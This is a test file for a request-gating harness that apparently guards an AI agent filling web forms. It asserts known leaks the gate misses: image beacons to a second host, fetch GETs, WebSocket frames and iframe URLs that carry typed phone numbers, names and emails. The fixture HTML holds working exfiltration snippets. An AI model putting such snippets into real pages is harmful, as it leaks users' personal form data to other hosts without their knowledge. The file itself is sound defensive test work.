// Known leaks the gate does not prevent (design limitation 12): GET subresources, WebSocket frames and subframe GET
// documents still leave after the first fill. These assert the leak, so a change in it is noticed.
import { describe, expect, it } from 'vitest';
import { agentFill, eventsOf, NE, seen, startForms, withGated } from '../fill/test/forms';

const T = 30_000;

describe('harness: sends()', () => {
  it('reports a non-GET and an unrouted GET, not a page route', async () => {
    const f = await startForms({ '/page': { html: 'p' } });
    try {
      await fetch(f.url('/page'));
      await fetch(f.url('/page'), { method: 'POST', body: 'x' });
      await fetch(f.url('/other?v=1'));
      expect(f.sends()).toEqual(['POST /page', 'GET /other?v=1']);
    } finally {
      await f.close();
    }
  });
});

describe('gate: known leaks (limitation 12)', () => {
  it('get-subresource', () =>
    withGated(
      { '/': { html: `<input id=a oninput="new Image().src='{B2}/px.gif?v='+this.value"><input id=b oninput="fetch('/q?c='+this.value)">` } },
      { b2: true },
      async (f, { page, gate }) => {
        await page.goto(f.url('/'));
        await agentFill(page, gate, '#a', '555-0100');
        await agentFill(page, gate, '#b', 'Austin');
        await seen(f, gate, 'GET', '/px.gif');
        await seen(f, gate, 'GET', '/q');
        expect(f.sends()).toEqual(expect.arrayContaining(['GET /px.gif?v=555-0100', 'GET /q?c=Austin']));
        expect(f.log.find((l) => l.url.startsWith('/px.gif'))?.host).toBe('127.0.0.2');
      },
    ), T);

  it('websocket', () =>
    withGated({ '/': { html: `<input id=a oninput="ws.send(this.value)"><script>ws=new WebSocket('ws://'+location.host+'/ws')</script>` } }, {}, async (f, { page, gate }) => {
      await page.goto(f.url('/'));
      await page.waitForFunction(() => (window as unknown as { ws: WebSocket }).ws.readyState === 1);
      await agentFill(page, gate, '#a', '555-0100');
      await page.waitForFunction(() => (window as unknown as { ws: WebSocket }).ws.bufferedAmount === 0);
      for (let i = 0; i < 40 && f.wsFrames() < 1; i++) await page.waitForTimeout(25);
      expect(f.wsFrames()).toBeGreaterThanOrEqual(1);
    }), T);

  it('iframe-get', () =>
    withGated(
      { '/': { html: `${NE}<script>em.onchange=()=>{const i=document.createElement('iframe');i.src='/record?fn='+fn.value+'&em='+em.value;document.body.append(i)}</script>` } },
      {},
      async (f, { page, gate }) => {
        await page.goto(f.url('/'));
        await agentFill(page, gate, '#fn', 'Ada Lovelace');
        await agentFill(page, gate, '#em', 'ada@x.io');
        await seen(f, gate, 'GET', '/record');
        expect(f.sends()).toEqual(['GET /record?fn=Ada%20Lovelace&em=ada@x.io']);
        expect(eventsOf(gate)).toContainEqual(expect.objectContaining({ verdict: 'pass', path: '/record', resourceType: 'Document' }));
      },
    ), T);
});
